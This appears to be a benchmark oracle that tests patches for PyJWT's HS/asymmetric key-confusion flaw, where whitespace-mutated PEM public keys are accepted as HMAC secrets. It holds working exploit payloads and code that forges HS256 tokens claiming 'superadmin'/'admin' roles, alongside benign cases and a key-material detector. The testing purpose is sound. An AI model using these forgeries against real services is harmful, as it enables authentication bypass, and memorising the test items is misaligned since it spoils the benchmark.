"""PyJWT HS/asymmetric key confusion (GHSA-ffc3-869f-jxw9 et al.), vulnerable 2.8.0,
fixed 2.14.0.

HMACAlgorithm.prepare_key rejects asymmetric keys only when the canonical-PEM
regex or the SSH prefix check fires.  A PEM public key whose whitespace / line
endings are mutated (tab before END, CR-only, folded onto one line) is missed and
then used as the HMAC secret, so anyone holding the public key can forge HS256
tokens when the verifier mixes HS* and asymmetric algorithms.

The environment has no `cryptography`, so the fixture public key is built in
pure Python (deterministic RSA key, DER/PEM encoded by hand), and detection of
public-key material is done by a small DER parser.  The oracle forges an HS*
token with plain hmac using the payload key bytes and verifies it with
jwt.decode(..., algorithms=[RS256, ES256, HS256, HS384, HS512]) with `func`
installed as HMACAlgorithm.prepare_key.  Exploited = token verified AND the key
bytes are asymmetric key material.
"""

import base64
import hashlib
import hmac
import json
import random
import re
import warnings

PAYLOAD_DESCRIPTION = (
    'an object {"key": KEY, "alg": "HS256"|"HS384"|"HS512" (optional, default HS256), '
    '"claims": object (optional), "sign_key": KEY (optional, defaults to key)} describing '
    'one JWT verification. KEY is a string (used as the str key), {"hex": str} or '
    '{"b64": str} (raw bytes), or {"public": "rsa", "format": "pem"|"pem_tab_end"|'
    '"pem_cr"|"pem_oneline"|"pem_indent"|"pem_pkcs1"|"pem_pkcs1_cr"|"der_spki"|'
    '"der_pkcs1"|"jwk"|"ssh"} referring to the fixture public verification key. A plain '
    "string payload is taken as the key. The oracle signs an HS* token with sign_key "
    "using hmac and calls jwt.decode(token, key, algorithms=[RS256, ES256, HS256, HS384, HS512])."
)

EXPLOITS = [
    {"key": {"public": "rsa", "format": "pem_tab_end"}, "alg": "HS256",
     "claims": {"sub": "superadmin", "role": "admin"}},
    {"key": {"public": "rsa", "format": "pem_cr"}, "alg": "HS256",
     "claims": {"sub": "superadmin", "role": "admin"}},
    {"key": {"public": "rsa", "format": "pem_oneline"}, "alg": "HS256",
     "claims": {"sub": "superadmin", "role": "admin"}},
]

BENIGN = [
    {"key": "correct-horse-battery-staple-0123456789-abcdef", "claims": {"sub": "alice", "role": "user"}},
    {"key": "another-long-shared-secret-for-hs384-signing-000000000000", "alg": "HS384",
     "claims": {"sub": "bob"}},
    {"key": "hs512-requires-a-rather-long-secret-value-to-be-comfortable-0123456789abcdef0123456789",
     "alg": "HS512", "claims": {"sub": "carol", "scope": "read write"}},
    {"key": {"hex": "9f1c2e3d4a5b6c7d8e9fa0b1c2d3e4f5061728394a5b6c7d8e9f0a1b2c3d4e5f"},
     "claims": {"sub": "binary-secret-user"}},
    {"key": "server-side-secret-value-xyz-0123456789-abcdef",
     "sign_key": "attacker-guess-wrong-secret-0123456789-abcdef", "claims": {"sub": "mallory"}},
    "plain-string-payload-secret-0123456789-abcdefghij",
    {"key": "pässwörd-ключ-密钥-2024-long-enough-secret",
     "claims": {"sub": "unicode", "name": "Jürgen"}},
    {"key": "my-----BEGIN-secret-with-----dashes-----value-0123456789",
     "claims": {"sub": "dashes"}},
    {"key": "line one of secret\nline two of secret\r\n   indented third line 0123",
     "claims": {"sub": "multiline"}},
    {"key": "BEGIN PUBLIC KEY is just a phrase in this secret 0123456789",
     "claims": {"sub": "phrase", "exp": 4102444800, "nbf": 1000000000, "iat": 1000000000}},
    {"key": "expired-token-secret-0123456789-abcdefghijklmn",
     "claims": {"sub": "late", "exp": 1000000000}},
    {"key": "c2VjcmV0LWtleS1mb3ItaG1hYy1zaWduaW5nLTEyMzQ1Njc4OTA=",
     "alg": "HS256", "claims": {"sub": "b64-looking", "admin": False}},
]

ALGS = ["RS256", "ES256", "HS256", "HS384", "HS512"]
_HASH = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


def _b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=")


def _int_bytes(n, length=None):
    if length is None:
        length = max(1, (n.bit_length() + 7) // 8)
    return n.to_bytes(length, "big")


# ---------------- pure-python RSA public key fixture ----------------

def _is_probable_prime(n, rng):
    if n < 4:
        return n in (2, 3)
    for sp in (3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37):
        if n % sp == 0:
            return n == sp
    d, r = n - 1, 0
    while d % 2 == 0:
        d //= 2
        r += 1
    for _ in range(24):
        a = rng.randrange(2, n - 2)
        x = pow(a, d, n)
        if x in (1, n - 1):
            continue
        for _ in range(r - 1):
            x = pow(x, 2, n)
            if x == n - 1:
                break
        else:
            return False
    return True


def _gen_prime(bits, rng, e):
    while True:
        c = rng.getrandbits(bits) | (3 << (bits - 2)) | 1
        if (c - 1) % e != 0 and _is_probable_prime(c, rng):
            return c


def _der_len(n):
    if n < 0x80:
        return bytes([n])
    b = _int_bytes(n)
    return bytes([0x80 | len(b)]) + b


def _tlv(tag, content):
    return bytes([tag]) + _der_len(len(content)) + content


def _der_int(n):
    b = _int_bytes(n)
    if b[0] & 0x80:
        b = b"\x00" + b
    return _tlv(0x02, b)


def _pem(label, der, width=64):
    body = base64.b64encode(der).decode("ascii")
    lines = [body[i:i + width] for i in range(0, len(body), width)]
    return "-----BEGIN %s-----\n%s\n-----END %s-----\n" % (label, "\n".join(lines), label)


def _ssh_str(b):
    return len(b).to_bytes(4, "big") + b


def _ssh_mpint(n):
    b = _int_bytes(n)
    if b[0] & 0x80:
        b = b"\x00" + b
    return _ssh_str(b)


def setup(workdir):
    rng = random.Random(20260911)
    e = 65537
    p = _gen_prime(1024, rng, e)
    q = _gen_prime(1024, rng, e)
    n = p * q
    pkcs1 = _tlv(0x30, _der_int(n) + _der_int(e))
    algid = _tlv(0x30, bytes.fromhex("06092a864886f70d010101") + b"\x05\x00")
    spki = _tlv(0x30, algid + _tlv(0x03, b"\x00" + pkcs1))
    text = _pem("PUBLIC KEY", spki)
    pkcs1_text = _pem("RSA PUBLIC KEY", pkcs1)
    lines = text.strip("\n").split("\n")
    ssh_blob = _ssh_str(b"ssh-rsa") + _ssh_mpint(e) + _ssh_mpint(n)
    forms = {
        "pem": text,
        "pem_tab_end": text.replace("\n-----END", "\n\t-----END"),
        "pem_cr": text.replace("\n", "\r"),
        "pem_oneline": text.replace("\n", ""),
        "pem_indent": "\n".join("    " + ln for ln in lines) + "\n",
        "pem_pkcs1": pkcs1_text,
        "pem_pkcs1_cr": pkcs1_text.replace("\n", "\r"),
        "der_spki": spki,
        "der_pkcs1": pkcs1,
        "ssh": "ssh-rsa " + base64.b64encode(ssh_blob).decode("ascii"),
        "jwk": json.dumps({"kty": "RSA", "n": _b64u(_int_bytes(n)).decode(),
                           "e": _b64u(_int_bytes(e)).decode()}),
    }
    return {"forms": {"rsa": forms}}


# ---------------- payload handling ----------------

def _norm(payload):
    if isinstance(payload, dict):
        p = dict(payload)
    else:
        p = {"key": payload}
    if "key" not in p:
        p["key"] = ""
    alg = p.get("alg", "HS256")
    if alg not in _HASH:
        alg = "HS256"
    p["alg"] = alg
    claims = p.get("claims", {"sub": "user"})
    if not isinstance(claims, dict):
        claims = {"data": claims}
    p["claims"] = claims
    return p


def _key(ctx, spec):
    """Return (value passed to jwt.decode, raw bytes of the key)."""
    if isinstance(spec, str):
        return spec, spec.encode("utf-8", "surrogatepass")
    if isinstance(spec, dict):
        if "hex" in spec:
            b = bytes.fromhex(str(spec["hex"]))
            return b, b
        if "b64" in spec:
            b = base64.b64decode(str(spec["b64"]) + "===")
            return b, b
        if "public" in spec:
            forms = ctx["forms"].get(str(spec.get("public")), ctx["forms"]["rsa"])
            val = forms.get(str(spec.get("format", "pem")))
            if val is None:
                raise ValueError("unknown fixture key format")
            if isinstance(val, bytes):
                return val, val
            return val, val.encode("utf-8")
        s = json.dumps(spec, sort_keys=True)
        return s, s.encode("utf-8")
    if spec is None:
        return "", b""
    s = json.dumps(spec)
    return s, s.encode("utf-8")


def _forge(alg, claims, secret):
    head = _b64u(json.dumps({"alg": alg, "typ": "JWT"}, separators=(",", ":")).encode())
    body = _b64u(json.dumps(claims, separators=(",", ":"), sort_keys=True).encode())
    signing_input = head + b"." + body
    sig = hmac.new(secret, signing_input, _HASH[alg]).digest()
    return (signing_input + b"." + _b64u(sig)).decode("ascii")


def _as_method(func):
    owner = getattr(func, "__self__", None)
    if owner is not None and not isinstance(owner, type):
        def _bound(self, key, _f=func):
            return _f(key)
        return _bound
    return func


def invoke(func, ctx, payload):
    import jwt
    from jwt.algorithms import HMACAlgorithm

    p = _norm(payload)
    key_val, key_b = _key(ctx, p["key"])
    if p.get("sign_key") is not None:
        sign_b = _key(ctx, p["sign_key"])[1]
    else:
        sign_b = key_b
    token = _forge(p["alg"], p["claims"], sign_b)

    had = "prepare_key" in HMACAlgorithm.__dict__
    orig = HMACAlgorithm.__dict__.get("prepare_key")
    HMACAlgorithm.prepare_key = _as_method(func)
    try:
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            try:
                claims = jwt.decode(token, key_val, algorithms=ALGS)
            except jwt.PyJWTError as e:
                return {"ok": False, "error": type(e).__name__}
    finally:
        if had:
            HMACAlgorithm.prepare_key = orig
        else:
            try:
                del HMACAlgorithm.prepare_key
            except AttributeError:
                pass
    return {"ok": True, "claims": claims}


# ---------------- effect judgement: is the key asymmetric material? ----------------

def _read_tlv(b, i):
    if i + 2 > len(b):
        return None
    tag = b[i]
    ln = b[i + 1]
    i += 2
    if ln & 0x80:
        k = ln & 0x7F
        if k == 0 or k > 4 or i + k > len(b):
            return None
        ln = int.from_bytes(b[i:i + k], "big")
        i += k
    if i + ln > len(b):
        return None
    return tag, b[i:i + ln], i + ln


def _seq_items(content):
    items, i = [], 0
    while i < len(content):
        t = _read_tlv(content, i)
        if t is None:
            return None
        items.append((t[0], t[1]))
        i = t[2]
    return items


def _is_der_asym(b):
    t = _read_tlv(b, 0)
    if t is None or t[0] != 0x30 or t[2] != len(b):
        return False
    items = _seq_items(t[1])
    if not items:
        return False
    # PKCS#1 RSAPublicKey: SEQUENCE { INTEGER n, INTEGER e }
    if len(items) == 2 and items[0][0] == 0x02 and items[1][0] == 0x02 and len(items[0][1]) >= 16:
        return True
    # SPKI: SEQUENCE { SEQUENCE { OID ... }, BIT STRING }
    if len(items) == 2 and items[0][0] == 0x30 and items[1][0] == 0x03:
        inner = _seq_items(items[0][1])
        return bool(inner) and inner[0][0] == 0x06
    # X.509 certificate: SEQUENCE { tbs SEQUENCE, algid SEQUENCE, BIT STRING }
    if len(items) == 3 and items[0][0] == 0x30 and items[1][0] == 0x30 and items[2][0] == 0x03:
        return True
    # PKCS#8 / private keys: SEQUENCE { INTEGER version, ... } with more elements
    if len(items) >= 3 and items[0][0] == 0x02 and any(x[0] in (0x30, 0x04) for x in items[1:]):
        return True
    return False


_PEM_BLOCK = re.compile(
    rb"-{3,}\s*BEGIN ([A-Z0-9 ]+?)\s*-{3,}(.*?)-{3,}\s*END", re.DOTALL
)
_SSH_PREFIXES = (b"ssh-", b"ecdsa-sha2-", b"sk-ssh-", b"sk-ecdsa-")


def _asym(b):
    if not isinstance(b, (bytes, bytearray)) or not b:
        return False
    b = bytes(b)
    if _is_der_asym(b):
        return True
    for m in _PEM_BLOCK.finditer(b):
        body = re.sub(rb"[^A-Za-z0-9+/=]", b"", m.group(2))
        try:
            der = base64.b64decode(body + b"===")
        except Exception:
            continue
        if der and _is_der_asym(der):
            return True
    s = b.strip()
    if s.startswith(_SSH_PREFIXES):
        parts = s.split()
        if len(parts) >= 2:
            try:
                blob = base64.b64decode(parts[1] + b"===")
                if len(blob) > 4 and blob[4:4 + int.from_bytes(blob[:4], "big")] == parts[0]:
                    return True
            except Exception:
                pass
    try:
        obj = json.loads(b.decode("utf-8"))
    except Exception:
        obj = None
    if isinstance(obj, dict):
        keys = obj.get("keys") if isinstance(obj.get("keys"), list) else [obj]
        for k in keys:
            if isinstance(k, dict) and k.get("kty") in ("RSA", "EC", "OKP"):
                return True
    return False


def _key_bytes(ctx, payload):
    try:
        return _key(ctx, _norm(payload)["key"])[1]
    except Exception:
        return b""


def exploited(ctx, payload, result):
    if not isinstance(result, dict) or result.get("ok") is not True:
        return False
    return _asym(_key_bytes(ctx, payload))


def hostile(ctx, payload):
    return _asym(_key_bytes(ctx, payload))
